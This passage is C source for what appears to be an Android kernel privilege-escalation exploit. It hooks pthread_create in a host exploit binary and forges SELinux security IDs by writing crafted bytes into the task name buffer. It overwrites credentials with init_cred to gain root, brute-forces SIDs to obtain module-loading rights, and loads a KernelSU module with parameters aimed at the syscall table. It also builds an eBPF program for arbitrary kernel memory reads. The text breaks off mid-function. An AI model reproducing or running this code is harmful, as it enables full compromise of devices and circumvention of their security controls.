#define _GNU_SOURCE
#include <sys/auxv.h>
#include <sys/prctl.h>
#include <time.h>
#include <fcntl.h>
#include <unistd.h>
#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include <errno.h>
#include <stdint.h>
#include <stdarg.h>
#include <signal.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <pthread.h>
#include <sys/mount.h>
#include <sys/xattr.h>
#include <dlfcn.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sched.h>
#include <dirent.h>
#ifndef SYS_syslog
#define SYS_syslog __NR_syslog
#endif

#define OFF_RUN_STAGE 0xb224UL
#define OFF_G_TEXT    0x16320UL
#define OFF_G_CUR     0x16318UL
#define COMM_TSEC_OFF 0x7a0UL
#define OFF_G_PROBE   0x162e0UL
#define OFF_STATE_SAVE 0x16360UL
#define OFF_STATE_LEN  0xb4UL
#define OFF_INIT_CRED 0x23b6d30ULL
#define OFF_KALLSYMS_LOOKUP_NAME 0x16f490ULL
#define OFF_SIG_ENFORCE 0x23ecc18ULL
#define OFF_MODULES_DISABLED 0x27fbe18ULL

static int logfd = -1;
static int kofd = -1;
static int ctxfd = -1;
static unsigned char *ko_buf;
static size_t ko_len;
static unsigned char *ksud_buf;
static size_t ksud_len;
static volatile int taken;
static volatile int injected, injecting;
static unsigned long main_base;
static int (*real_pch)(pthread_t *, const pthread_attr_t *, void *(*)(void *), void *);
static char *shlog;
static size_t shoff;
static int g_stop_at = -999;
static int g_mark_pids[16];
static int g_mark_n;
static char g_mark_arg[160];

static void scan_mark_pids(void)
{
    static const char *wanted[] = { "adbd", "zygote", "zygote64", "sh", "ksud" };
    DIR *d = opendir("/proc");
    struct dirent *de;
    if (!d) return;
    while ((de = readdir(d)) != NULL && g_mark_n < 16) {
        if (de->d_name[0] < '1' || de->d_name[0] > '9') continue;
        int pid = atoi(de->d_name);
        char path[64], comm[32];
        snprintf(path, sizeof(path), "/proc/%d/comm", pid);
        int fd = open(path, O_RDONLY);
        if (fd < 0) continue;
        ssize_t n = read(fd, comm, sizeof(comm) - 1); close(fd);
        if (n <= 0) continue;
        comm[n] = 0;
        for (ssize_t i = 0; i < n; i++) if (comm[i] == '\n') comm[i] = 0;
        int match = 0;
        for (size_t w = 0; w < sizeof(wanted) / sizeof(wanted[0]); w++)
            if (!strcmp(comm, wanted[w])) { match = 1; break; }
        if (!match) {
            snprintf(path, sizeof(path), "/proc/%d/cmdline", pid);
            int cfd = open(path, O_RDONLY);
            if (cfd >= 0) {
                char cmd[64]; memset(cmd, 0, sizeof(cmd));
                ssize_t cn = read(cfd, cmd, sizeof(cmd) - 1); close(cfd);
                for (size_t w = 0; w < sizeof(wanted) / sizeof(wanted[0]); w++)
                    if (cn > 0 && !strncmp(cmd, wanted[w], strlen(wanted[w]))) { match = 1; break; }
            }
        }
        if (!match) continue;
        int dup = 0;
        for (int i = 0; i < g_mark_n; i++) if (g_mark_pids[i] == pid) dup = 1;
        if (!dup) g_mark_pids[g_mark_n++] = pid;
    }
    closedir(d);
    size_t off = 0;
    for (int i = 0; i < g_mark_n && off + 12 < sizeof(g_mark_arg); i++)
        off += (size_t)snprintf(g_mark_arg + off, sizeof(g_mark_arg) - off, "%s%d",
                                i ? "," : "", g_mark_pids[i]);
}

static void lg(const char *fmt, ...) {
    if (!shlog) return;
    char b[512]; va_list ap; va_start(ap, fmt);
    int n = vsnprintf(b, sizeof(b), fmt, ap); va_end(ap);
    if (n <= 0) return;
    if (n > (int)sizeof(b) - 1) n = (int)sizeof(b) - 1;
    if (shoff + (size_t)n + 2 >= 16384) return;
    memcpy(shlog + shoff, b, (size_t)n); shoff += (size_t)n; shlog[shoff++] = '\n'; shlog[shoff] = 0;
    __sync_synchronize();
}
static long read_dec_file(const char *path) {
    char b[64]; int fd = open(path, O_RDONLY);
    if (fd < 0) return -errno;
    ssize_t n = read(fd, b, sizeof(b)-1); int e = errno; close(fd);
    if (n <= 0) return -e;
    b[n] = 0; return strtol(b, NULL, 10);
}
static void read_self_ctx(char *out, size_t n) {
    out[0] = 0;
    if (ctxfd >= 0) {
        lseek(ctxfd, 0, SEEK_SET); errno = 0;
        ssize_t r = read(ctxfd, out, n - 1); int e = errno;
        if (r > 0) { out[r] = 0; for (ssize_t i = 0; i < r; i++) if (out[i] == '\n') out[i] = 0; return; }
        snprintf(out, n, "<fdread ret=%zd errno=%d>", r, e); return;
    }
    int fd = open("/proc/self/attr/current", O_RDONLY);
    if (fd < 0) { snprintf(out, n, "<open errno=%d>", errno); return; }
    ssize_t r = read(fd, out, n - 1); int e = errno; close(fd);
    if (r <= 0) { snprintf(out, n, "<read ret=%zd errno=%d>", r, e); return; }
    out[r] = 0; for (ssize_t i = 0; i < r; i++) if (out[i] == '\n') out[i] = 0;
    (void)ctxfd;
}
static void fresh_ctx(char *out, size_t n) {
    out[0] = 0; int fd = open("/proc/self/attr/current", O_RDONLY);
    if (fd < 0) { snprintf(out, n, "<open errno=%d>", errno); return; }
    ssize_t r = read(fd, out, n - 1); int e = errno; close(fd);
    if (r <= 0) { snprintf(out, n, "<read ret=%zd errno=%d>", r, e); return; }
    out[r] = 0; for (ssize_t i = 0; i < r; i++) if (out[i] == '\n') out[i] = 0;
}
/* Program the 16-byte comm buffer exactly.  PR_SET_NAME uses strlcpy:
 * each call copies a non-NUL prefix and terminates one byte with NUL.
 * Layering from long to short writes therefore produces arbitrary bytes
 * (byte 15 must be zero). */
static int set_comm16(const unsigned char t[16]) {
    if (t[15] != 0) return -1;
    unsigned char b[16];
    for (int i = 0; i < 15; i++) b[i] = t[i] ? t[i] : 'A';
    b[15] = 0;
    int r = prctl(PR_SET_NAME, b, 0, 0, 0);
    if (r != 0) return r;
    for (int z = 14; z >= 0; z--) {
        if (t[z] != 0) continue;
        memset(b, 0, sizeof(b));
        for (int i = 0; i < z; i++) b[i] = t[i] ? t[i] : 'A';
        b[z] = 0;
        r = prctl(PR_SET_NAME, b, 0, 0, 0);
        if (r != 0) return r;
    }
    return 0;
}
/* Fake task_security_struct at current->comm: osid bytes0..3, sid 4..7,
 * exec/create keycreate zero. */
static int install_fake_sid(unsigned int sid) {
    unsigned char t[16]; memset(t, 0, sizeof(t));
    t[0] = 'A'; t[1] = 'A'; t[2] = 'A'; t[3] = 'A';
    t[4] = (unsigned char)(sid & 0xffu);
    t[5] = (unsigned char)((sid >> 8) & 0xffu);
    t[6] = (unsigned char)((sid >> 16) & 0xffu);
    t[7] = (unsigned char)((sid >> 24) & 0xffu);
    return set_comm16(t);
}
static int install_comm_raw(const unsigned char t[16]) { return set_comm16(t); }
static volatile unsigned long *g_sh;
#define N_HELPERS 1
#define STAGE_HELPER 0
#define POST_BASE STAGE_HELPER
static pid_t g_helper_pid[N_HELPERS];
static void helper_loop(int idx) {
    (void)idx;
    prctl(PR_SET_NAME, "ksuhelper", 0, 0, 0);
    volatile unsigned long *s = g_sh + (unsigned long)idx * 64UL;
    unsigned long last = 0;
    for (;;) {
        unsigned long seq = __atomic_load_n(&s[0], __ATOMIC_ACQUIRE);
        if (seq == ~0UL) _exit(0);
        if (seq != 0 && seq != last) {
            last = seq;
            if (idx >= 1) {
                int nsock = socket(AF_INET, SOCK_DGRAM, 0);
                if (nsock >= 0) *(volatile int *)(main_base + 0x16310UL) = nsock;
                int (*stage)(uint64_t,uint64_t) = (int (*)(uint64_t,uint64_t))(main_base + OFF_RUN_STAGE);
                int r = stage(s[2], s[3]);
                s[4] = (unsigned long)(long)r;
                __sync_synchronize();
                __atomic_store_n(&s[1], seq, __ATOMIC_RELEASE);
                continue;
            }
            pid_t ch = fork();
            if (ch == 0) {
                int (*stage)(uint64_t,uint64_t) = (int (*)(uint64_t,uint64_t))(main_base + OFF_RUN_STAGE);
                int nsock = socket(AF_INET, SOCK_DGRAM, 0);
                if (nsock >= 0) *(volatile int *)(main_base + 0x16310UL) = nsock;
                int r = stage(s[2], s[3]);
                s[4] = (unsigned long)(long)r;
                __sync_synchronize();
                __atomic_store_n(&s[1], seq, __ATOMIC_RELEASE);
                _exit(0);
            } else if (ch > 0) {
                int st = 0; waitpid(ch, &st, 0);
            } else {
                s[4] = ~0UL; __sync_synchronize();
                __atomic_store_n(&s[1], seq, __ATOMIC_RELEASE);
            }
        }
        struct timespec ts = { 0, 20000000 };
        syscall(SYS_nanosleep, &ts, NULL);
    }
}
static int helper_stage_idx(int idx, unsigned long pcval, unsigned long target, unsigned long *result) {
    if (!g_sh || g_sh == (void *)-1 || idx < 0 || idx >= N_HELPERS) return -1;
    volatile unsigned long *s = g_sh + (unsigned long)idx * 64UL;
    unsigned long seq = ++s[5];
    s[2] = pcval; s[3] = target; s[4] = ~0UL;
    __sync_synchronize();
    __atomic_store_n(&s[0], seq, __ATOMIC_RELEASE);
    struct timespec ts = { 0, 3000000 };
    for (int i = 0; i < 6000; i++) {
        if (__atomic_load_n(&s[1], __ATOMIC_ACQUIRE) == seq) {
            if (result) *result = s[4];
            return 0;
        }
        syscall(SYS_nanosleep, &ts, NULL);
    }
    return -2;
}
__attribute__((constructor)) static void handoff_ctor(void) {
    logfd = open("/data/local/tmp/ksu_handoff.log", O_RDWR|O_CREAT|O_TRUNC, 0666);
    if (logfd >= 0 && ftruncate(logfd, 16384) == 0) {
        void *m = mmap(NULL, 16384, PROT_READ|PROT_WRITE, MAP_SHARED, logfd, 0);
        if (m != MAP_FAILED) { shlog = (char *)m; memset(shlog, 0, 16384); }
    }
    g_stop_at = (int)read_dec_file("/data/local/tmp/stop_at");
    mkdir("/data/local/tmp/ksumnt", 0777);
    ctxfd = open("/proc/self/attr/current", O_RDONLY);
    kofd = open("/data/local/tmp/kernelsu.ko", O_RDONLY);
    if (kofd >= 0) {
        struct stat st;
        if (fstat(kofd, &st) == 0 && st.st_size > 0) {
            ko_len = (size_t)st.st_size;
            ko_buf = (unsigned char *)mmap(NULL, ko_len, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
            if (ko_buf != MAP_FAILED) {
                size_t off = 0;
                while (off < ko_len) { ssize_t n = pread(kofd, ko_buf+off, ko_len-off, (off_t)off); if (n <= 0) break; off += (size_t)n; }
                if (off != ko_len) ko_len = 0;
            } else { ko_buf = NULL; ko_len = 0; }
        }
    }
    {
        int kfd = open("/data/local/tmp/ksud", O_RDONLY);
        if (kfd >= 0) {
            struct stat st;
            if (fstat(kfd, &st) == 0 && st.st_size > 0) {
                ksud_len = (size_t)st.st_size;
                ksud_buf = mmap(NULL, ksud_len, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
                if (ksud_buf != MAP_FAILED) {
                    size_t off = 0;
                    while (off < ksud_len) { ssize_t n = pread(kfd, ksud_buf + off, ksud_len - off, (off_t)off); if (n <= 0) break; off += (size_t)n; }
                    if (off != ksud_len) ksud_len = 0;
                } else { ksud_buf = NULL; ksud_len = 0; }
            }
            close(kfd);
        }
    }
    main_base = (unsigned long)getauxval(AT_PHDR) - 64UL;
    real_pch = (int (*)(pthread_t *, const pthread_attr_t *, void *(*)(void *), void *))dlsym(RTLD_NEXT, "pthread_create");
    scan_mark_pids();
    lg("ctor uid=%d base=%#lx ko_len=%zu ko_buf=%d ksud_len=%zu shlog=%d real_pch=%d ctxfd=%d", (int)getuid(), main_base, ko_len, ko_buf != NULL, ksud_len, shlog != NULL, real_pch != NULL, ctxfd);
    lg("mark_pids n=%d arg=%s", g_mark_n, g_mark_arg);
}
static void get_comm(unsigned long *lo, unsigned long *hi) {
    unsigned char nm[16]; memset(nm, 0, sizeof(nm));
    prctl(PR_GET_NAME, nm, 0, 0, 0);
    memcpy(lo, nm, 8); memcpy(hi, nm + 8, 8);
}
static void takeover(void);
static void run_injected_stages(unsigned long gtext) {
    unsigned char saved[0xc0];
    unsigned long gcur = *(volatile unsigned long *)(main_base + OFF_G_CUR);
    unsigned long F = gcur + COMM_TSEC_OFF;
    unsigned long right = gtext + OFF_INIT_CRED + 0x78UL;
    unsigned long lo = 0, hi = 0;
    memcpy(saved, (void *)(main_base + OFF_STATE_SAVE), OFF_STATE_LEN);
    lg("INJECT pre-stage start gcur=%#lx F=%#lx right=%#lx uid=%d", gcur, F, right, (int)getuid());
    g_sh = (volatile unsigned long *)mmap(NULL, 65536, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    if (g_sh != MAP_FAILED) {
        memset((void *)g_sh, 0, 65536);
        int nfork = 0;
        for (int hi2 = 0; hi2 < N_HELPERS; hi2++) {
            pid_t hp = fork();
            if (hp == 0) { helper_loop(hi2); _exit(0); }
            if (hp > 0) { g_helper_pid[hi2] = hp; nfork++; }
        }
        lg("HELPER pool forked n=%d first=%d", nfork, (int)g_helper_pid[0]);
    }
    int fr = install_fake_sid(1);
    get_comm(&lo, &hi);
    lg("INJECT fake_sid1 ret=%d comm lo=%016lx hi=%016lx", fr, lo, hi);
    {
        int root_ok = 0;
        for (int ci = 0; ci < 6; ci++) {
            unsigned long cr = ~0UL;
            int chr = helper_stage_idx(STAGE_HELPER, gtext + OFF_INIT_CRED, gcur + 0x618UL, &cr);
            long uid = syscall(SYS_getuid), euid = syscall(SYS_geteuid);
            lg("INJECT cred#%d helper_ret=%d stage_ret=%ld uid=%ld euid=%ld",
               ci, chr, (long)cr, uid, euid);
            if (chr != 0 || cr != 0) break;
            if (uid == 0 && euid == 0) { root_ok = 1; break; }
        }
        if (root_ok) {
            char tctx[160];
            int actual_ok = 0;
            install_fake_sid(30);
            fresh_ctx(tctx, sizeof(tctx));
            lg("INJECT cred root; sid30 ctx before real_cred=[%s]", tctx);
            for (int ri = 0; ri < 6; ri++) {
                unsigned long rr = ~0UL;
                int hr = helper_stage_idx(STAGE_HELPER, gtext + OFF_INIT_CRED, gcur + 0x7d0UL, &rr);
                install_fake_sid(30);
                fresh_ctx(tctx, sizeof(tctx));
                lg("INJECT real_cred#%d helper_ret=%d stage_ret=%ld sid30 ctx=[%s]",
                   ri, hr, (long)rr, tctx);
                if (hr != 0 || rr != 0) break;
                if (strcmp(tctx, "u:r:kernel:s0") == 0) break;
            }
            lg("INJECT sid30 ctx before ACTUAL=[%s]", tctx);
            for (int ai = 0; ai < 8 && !actual_ok; ai++) {
                char prevctx[160];
                strncpy(prevctx, tctx, sizeof(prevctx) - 1);
                prevctx[sizeof(prevctx) - 1] = 0;
                unsigned long st_ret = ~0UL;
                int hr = helper_stage_idx(STAGE_HELPER, F, right, &st_ret);
                install_fake_sid(30);
                fresh_ctx(tctx, sizeof(tctx));
                lg("INJECT ACTUAL#%d helper_ret=%d stage_ret=%ld sid30 ctx=[%s]",
                   ai, hr, (long)st_ret, tctx);
                if (strcmp(tctx, "u:r:init:s0") == 0) actual_ok = 1;
                if (strcmp(tctx, "u:r:shell:s0") == 0 && strcmp(prevctx, "u:r:shell:s0") != 0) {
                    break;
                }
                if (hr != 0 || st_ret != 0) break;
            }
            if (strcmp(tctx, "u:r:shell:s0") == 0) {
                for (int ri = 0; ri < 6; ri++) {
                    unsigned long rr = ~0UL;
                    int hr = helper_stage_idx(STAGE_HELPER, gtext + OFF_INIT_CRED, gcur + 0x7d0UL, &rr);
                    install_fake_sid(30);
                    fresh_ctx(tctx, sizeof(tctx));
                    lg("INJECT post-ACTUAL real_cred#%d helper_ret=%d stage_ret=%ld sid30 ctx=[%s]",
                       ri, hr, (long)rr, tctx);
                    if (strcmp(tctx, "u:r:init:s0") == 0) { actual_ok = 1; break; }
                    if (hr != 0 || rr != 0) break;
                }
            }
            if (actual_ok) {
                lg("INJECT ROOT+sid redirect confirmed; taking over directly");
                takeover();
                lg("INJECT takeover returned");
            } else {
                lg("INJECT cred root reached but ACTUAL redirect not confirmed");
                lg("INJECT actual miss abort; parking");
                for (;;) { struct timespec ts = { 1, 0 }; syscall(SYS_nanosleep, &ts, NULL); }
            }
        } else {
            lg("INJECT cred miss abort; parking");
            for (;;) { struct timespec ts = { 1, 0 }; syscall(SYS_nanosleep, &ts, NULL); }
        }
    }
    memcpy((void *)(main_base + OFF_STATE_SAVE), saved, OFF_STATE_LEN);
    __sync_synchronize();
    lg("INJECT preready resuming original fullroot");
}
int pthread_create(pthread_t *thread, const pthread_attr_t *attr, void *(*start_routine)(void *), void *arg) {
    if (!real_pch) real_pch = (int (*)(pthread_t *, const pthread_attr_t *, void *(*)(void *), void *))dlsym(RTLD_NEXT, "pthread_create");
    if (!injected && !injecting && main_base) {
        int probe = *(volatile int *)(main_base + OFF_G_PROBE);
        unsigned long gt = *(volatile unsigned long *)(main_base + OFF_G_TEXT);
        if (probe == 45 && gt > 0xffffff0000000000UL) {
            injected = 1; injecting = 1;
            lg("HOOK first pthread_create in mode45: injecting pre-root stages");
            run_injected_stages(gt);
            injecting = 0;
        }
    }
    return real_pch(thread, attr, start_routine, arg);
}
static void run_setup(void) {
    unsigned int shell_sid = 30;
    char tctx[160];
    for (unsigned int sid = 1; sid <= 4096; sid++) {
        install_fake_sid(sid);
        fresh_ctx(tctx, sizeof(tctx));
        if (!strcmp(tctx, "u:r:shell:s0")) { shell_sid = sid; break; }
    }
    install_fake_sid(shell_sid);
    fresh_ctx(tctx, sizeof(tctx));
    lg("SHELL SID=%u ctx=[%s]", shell_sid, tctx);
    {
        int kfd = -1;
        errno = 0;
        long rr = syscall(SYS_reboot, 0xdeadbeef, 0xcafebabe, 0, &kfd);
        lg("DIRECT FD test reboot_ret=%ld fd=%d errno=%d", rr, kfd, errno);
    }
    pid_t ch = fork();
    if (ch == 0) {
        unlink("/data/local/tmp/ksud_test.log");
        int lfd = open("/data/local/tmp/ksud_test.log", O_WRONLY|O_CREAT|O_TRUNC, 0666);
        if (lfd >= 0) { dup2(lfd, 1); dup2(lfd, 2); close(lfd); }
        execl("/data/local/tmp/ksud", "ksud", "debug", "info", NULL);
        int ee = errno;
        int lfd2 = open("/data/local/tmp/ksud_exec_err.log", O_WRONLY|O_CREAT|O_TRUNC, 0666);
        if (lfd2 >= 0) { dprintf(lfd2, "execl failed errno=%d\n", ee); close(lfd2); }
        _exit(127);
    }
    if (ch > 0) {
        int st = 0; waitpid(ch, &st, 0);
        lg("ksud test child pid=%d status=%d", ch, st);
        char ob[512]; int ofd = open("/data/local/tmp/ksud_test.log", O_RDONLY);
        if (ofd >= 0) {
            ssize_t on = read(ofd, ob, sizeof(ob) - 1); close(ofd);
            if (on > 0) { ob[on] = 0; for (ssize_t i = 0; i < on; i++) if (ob[i] == '\n') ob[i] = '|'; lg("ksud output: %s", ob); }
        }
    }
    else lg("ksud fork failed errno=%d", errno);
}

/* ---------------- eBPF arbitrary kernel read ---------------- */
#ifndef __NR_bpf
#define __NR_bpf 280
#endif
struct kinsn { uint8_t code; uint8_t regs; int16_t off; int32_t imm; };
#define KREGS(d,s) ((uint8_t)(((d) & 0xf) | (((s) & 0xf) << 4)))
#define KI(code,d,s,o,i) { (code), KREGS((d),(s)), (int16_t)(o), (int32_t)(i) }
struct kattr_map { uint32_t map_type, key_size, value_size, max_entries, map_flags, inner_map_fd, numa_node; char map_name[16]; uint32_t map_ifindex, btf_fd, btf_key_type_id, btf_value_type_id; };
struct kattr_elem { uint32_t map_fd, pad; uint64_t key, value, flags; };
struct kattr_prog { uint32_t prog_type, insn_cnt; uint64_t insns, license; uint32_t log_level, log_size; uint64_t log_buf; uint32_t kern_version, prog_flags; char prog_name[16]; uint32_t prog_ifindex, expected_attach_type; };
struct kattr_rawtp { uint64_t name; uint32_t prog_fd, pad; };
struct kbpval { uint64_t addr, result, seq, status, pad[4]; };
static int g_bmap = -1, g_bprog = -1, g_brtp = -1;
static char g_blog[16384];
static int bpf_open_map(void) {
    struct kattr_map a; memset(&a, 0, sizeof(a));
    a.map_type = 2; a.key_size = 4; a.value_size = 64; a.max_entries = 1;
    return (int)syscall(__NR_bpf, 0, &a, sizeof(a));
}
static int bpf_install_read_prog(int mapfd) {
    struct kinsn in[22]; memset(in, 0, sizeof(in));
    in[0]  = (struct kinsn)KI(0x62, 10, 0, -4, 0);          /* *(u32 *)(fp-4)=0 */
    in[1]  = (struct kinsn)KI(0x18, 1, 1, 0, mapfd);        /* ldimm64 r1, mapfd */
    in[2]  = (struct kinsn)KI(0x00, 0, 0, 0, 0);
    in[3]  = (struct kinsn)KI(0xbf, 2, 10, 0, 0);           /* r2 = fp */
    in[4]  = (struct kinsn)KI(0x07, 2, 0, 0, -4);           /* r2 += -4 */
    in[5]  = (struct kinsn)KI(0x85, 0, 0, 0, 1);            /* call map_lookup_elem */
    in[6]  = (struct kinsn)KI(0x15, 0, 0, 13, 0);           /* if r0==0 goto 20 */
    in[7]  = (struct kinsn)KI(0xbf, 6, 0, 0, 0);            /* r6 = r0 */
    in[8]  = (struct kinsn)KI(0x79, 3, 6, 0, 0);            /* r3 = *(u64 *)(r6+0) addr */
    in[9]  = (struct kinsn)KI(0x15, 3, 0, 10, 0);           /* if r3==0 goto 20 */
    in[10] = (struct kinsn)KI(0xbf, 1, 10, 0, 0);           /* r1 = fp */
    in[11] = (struct kinsn)KI(0x07, 1, 0, 0, -16);          /* r1 += -16 */
    in[12] = (struct kinsn)KI(0xb7, 2, 0, 0, 8);            /* r2 = 8 */
    in[13] = (struct kinsn)KI(0x85, 0, 0, 0, 4);            /* bpf_probe_read(r1,r2,r3) */
    in[14] = (struct kinsn)KI(0x7b, 6, 0, 24, 0);           /* *(u64 *)(r6+24)=r0 status */
    in[15] = (struct kinsn)KI(0x79, 7, 10, -16, 0);         /* r7 = *(u64 *)(fp-16) */
    in[16] = (struct kinsn)KI(0x7b, 6, 7, 8, 0);            /* *(u64 *)(r6+8)=r7 result */
    in[17] = (struct kinsn)KI(0x79, 8, 6, 16, 0);           /* r8 = seq */
    in[18] = (struct kinsn)KI(0x07, 8, 0, 0, 1);            /* r8 += 1 */
    in[19] = (struct kinsn)KI(0x7b, 6, 8, 16, 0);           /* store seq */
    in[20] = (struct kinsn)KI(0xb7, 0, 0, 0, 0);            /* r0 = 0 */
    in[21] = (struct kinsn)KI(0x95, 0, 0, 0, 0);            /* exit */
    struct kattr_prog a; memset(&a, 0, sizeof(a));
    memset(g_blog, 0, sizeof(g_blog));
    a.prog_type = 17; a.insn_cnt = 22; a.insns = (uint64_t)(uintptr_t)in;
    a.license = (uint64_t)(uintptr_t)"GPL";
    a.log_level = 1; a.log_size = sizeof(g_blog); a.log_buf = (uint64_t)(uintptr_t)g_blog;
    int fd = (int)syscall(__NR_bpf, 5, &a, sizeof(a));
    return fd;
}
static int bpf_attach_sched(int progfd) {
    struct kattr_rawtp a; memset(&a, 0, sizeof(a));
    a.name = (uint64_t)(uintptr_t)"sched_switch"; a.prog_fd = (uint32_t)progfd;
    return (int)syscall(__NR_bpf, 17, &a, sizeof(a));
}
static int bpf_map_write_raw(int fd, const void *val) {
    uint32_t key = 0; struct kattr_elem e; memset(&e, 0, sizeof(e));
    e.map_fd = (uint32_t)fd; e.key = (uint64_t)(uintptr_t)&key; e.value = (uint64_t)(uintptr_t)val; e.flags = 0;
    return (int)syscall(__NR_bpf, 2, &e, sizeof(e));
}
static int bpf_rd64(uint64_t addr, uint64_t *out) {
    uint32_t key = 0; struct kbpval v; memset(&v, 0, sizeof(v));
    v.addr = addr; struct kattr_elem e; memset(&e, 0, sizeof(e));
    e.map_fd = (uint32_t)g_bmap; e.key = (uint64_t)(uintptr_t)&key; e.value = (uint64_t)(uintptr_t)&v; e.flags = 0;
    if (syscall(__NR_bpf, 2, &e, sizeof(e)) != 0) return -1000 - errno;
    struct timespec ts = { 0, 1000000 };
    for (int i = 0; i < 8; i++) {
        syscall(SYS_nanosleep, &ts, NULL);
        memset(&v, 0, sizeof(v));
        if (syscall(__NR_bpf, 1, &e, sizeof(e)) != 0) return -2000 - errno;
        if (v.seq > 0 && v.status == 0) { *out = v.result; return 0; }
    }
    return (int)v.status ? (int)v.status : -3001;
}
static void takeover(void) {
    unsigned long gtext = *(volatile unsigned long *)(main_base + OFF_G_TEXT);
    unsigned long kln = gtext + OFF_KALLSYMS_LOOKUP_NAME;
    char params[256];
    int r0 = install_fake_sid(1); int e0 = errno;
    char ctx[160], lastctx[160];
    read_self_ctx(ctx, sizeof(ctx));
    lg("takeover uid=%d euid=%d gtext=%#lx restore_sid1_ret=%d errno=%d ctx1=[%s]", (int)getuid(), (int)geteuid(), gtext, r0, e0, ctx);
    strncpy(lastctx, ctx, sizeof(lastctx)-1); lastctx[sizeof(lastctx)-1]=0;
    if (r0 != 0) { lg("cannot rewrite comm under fake tsec; abort"); return; }
    {
        int (*stage)(uint64_t,uint64_t) = (int (*)(uint64_t,uint64_t))(main_base + OFF_RUN_STAGE);
        long pv0 = read_dec_file("/proc/sys/kernel/perf_event_paranoid");
        int pzr = stage(gtext + 0x238e280UL - 8, 0);
        long pv1 = read_dec_file("/proc/sys/kernel/perf_event_paranoid");
        lg("POSTROOT ZEROTEST perf %ld -> %ld stage_ret=%d", pv0, pv1, pzr);
        install_fake_sid(1);
    }
    snprintf(params, sizeof(params),
             "kln=0x%lx level=3 allow_shell=1 stop_at=%d ksu_trace_addr=0x%lx "
             "sys_call_table=0x%lx ni_syscall=0x%lx mark_pids=%s",
             kln, g_stop_at, gtext + 0x238e284UL, gtext + 0x1581ea0UL,
             gtext + 0x58230UL, g_mark_arg);
    int loaded = 0, last_err = 0; unsigned int found_sid = 0; unsigned int cap_pass = 0; unsigned int admin_pass = 0; int odd_logs = 0;
    int ctx_ok = 0, ctx_fail = 0; int admin_logs = 0; int open_ok = 0, open_fail = 0;
    int sh_eperm = 0, sh_efault = 0, sh_other = 0, sid_fail = 0;
    unsigned int admin_sids[64]; int n_admin = 0;
    unsigned int cap_sids[32]; int n_cap = 0;
    for (unsigned int sid = 1; sid <= 4096 && !loaded; sid++) {
        if (install_fake_sid(sid) != 0) { sid_fail++; continue; }
        if (open_ok < 12) {
            int ofd = open("/proc/self/attr/current", O_RDONLY);
            if (ofd >= 0) { open_ok++; lg("OPENOK sid=%u", sid); close(ofd); } else open_fail++;
        }
        errno = 0;
        long shr = syscall(SYS_sethostname, (void *)1, 1); int she = errno;
        if (shr == -1 && she == 14) {
            admin_pass++; sh_efault++;
            if (n_admin < 64) admin_sids[n_admin++] = sid;
            if (admin_logs < 30) { admin_logs++; fresh_ctx(ctx, sizeof(ctx)); lg("ADMIN sid=%u sethostname=EFAULT freshctx=[%s]", sid, ctx); }
        } else if (shr == -1 && she == 1) { sh_eperm++; }
        else { sh_other++; if (sh_other <= 5) lg("SHOTHER sid=%u ret=%ld errno=%d", sid, shr, she); }
        errno = 0;
        long dm = syscall(SYS_delete_module, "ksu_probe_missing", 0); int de = errno;
        if (dm == -1 && de == 2) {
            cap_pass++;
            if (n_cap < 32) cap_sids[n_cap++] = sid;
            fresh_ctx(ctx, sizeof(ctx));
            lg("CAND sid=%u delmod=ENOENT CAP_SYS_MODULE ok freshctx=[%s]", sid, ctx);
            errno = 0;
            long ir = syscall(__NR_init_module, ko_buf, ko_len, params);
            int ie = errno; last_err = ie;
            lg("  init_module sid=%u ret=%ld errno=%d", sid, ir, ie);
            if (ir == 0) { loaded = 1; found_sid = sid; break; }
            if (ie == 126 || ie == 129) { lg("signature gate still active errno=%d, stop scan", ie); break; }
        } else if (de != 1) {
            if (odd_logs < 8) { lg("odd delmod sid=%u ret=%ld errno=%d", sid, dm, de); odd_logs++; }
        }
    }
    lg("SIDSCAN done loaded=%d sid=%u admin_pass=%u cap_pass=%u last_errno=%d uid=%d euid=%d open_ok=%d open_fail=%d sh_eperm=%d sh_efault=%d sh_other=%d sid_fail=%d", loaded, found_sid, admin_pass, cap_pass, last_err, (int)getuid(), (int)geteuid(), open_ok, open_fail, sh_eperm, sh_efault, sh_other, sid_fail);
    install_fake_sid(1);
    unsigned int found_target_sid = 0;
    if (!loaded && n_admin > 0) {
        const char *kpath = "/mnt/ksu0.ko";
        int mounted = 0; unsigned int mount_sid = 0;
        for (int ai = 0; ai < n_admin && !mounted; ai++) {
            unsigned int sid = admin_sids[ai];
            install_fake_sid(sid);
            errno = 0;
            long mr = syscall(__NR_mount, "tmpfs", "/mnt", "tmpfs", 6UL, "size=4194304,mode=0755");
            if (mr == 0) { mounted = 1; mount_sid = sid; }
        }
        lg("NEW mount tmpfs at /mnt ok=%d sid=%u", mounted, mount_sid);
        int created = 0;
        if (mounted) {
            for (unsigned int sid = 1; sid <= 4096 && !created; sid++) {
                if (install_fake_sid(sid) != 0) continue;
                errno = 0;
                int wfd = open(kpath, O_CREAT|O_RDWR|O_TRUNC, 0644);
                if (wfd < 0) continue;
                ssize_t tot = 0; int werr = 0;
                while (tot < (ssize_t)ko_len) { ssize_t w = write(wfd, ko_buf + tot, ko_len - (size_t)tot); if (w <= 0) { werr = errno; break; } tot += w; }
                close(wfd);
                if (tot == (ssize_t)ko_len) { created = 1; lg("NEW wrote %s sid=%u bytes=%zd", kpath, sid, tot); }
                else lg("NEW short write sid=%u tot=%zd errno=%d", sid, tot, werr);
            }
        }
        if (created) {
            struct rlimit rl; rl.rlim_cur = RLIM_INFINITY; rl.rlim_max = RLIM_INFINITY;
            for (int ai = 0; ai < n_admin; ai++) {
                install_fake_sid(admin_sids[ai]); errno = 0;
                int sr = setrlimit(RLIMIT_MEMLOCK, &rl);
                lg("RLIMIT sid=%u ret=%d errno=%d", admin_sids[ai], sr, errno);
                if (sr == 0) break;
            }
            unsigned int bpf_sid = 0;
            for (int ai = 0; ai < n_admin && !bpf_sid; ai++) {
                unsigned int sid = admin_sids[ai];
                install_fake_sid(sid);
                errno = 0; int mfd = bpf_open_map(); int me = errno;
                if (mfd < 0) { lg("BPFMAP sid=%u errno=%d", sid, me); continue; }
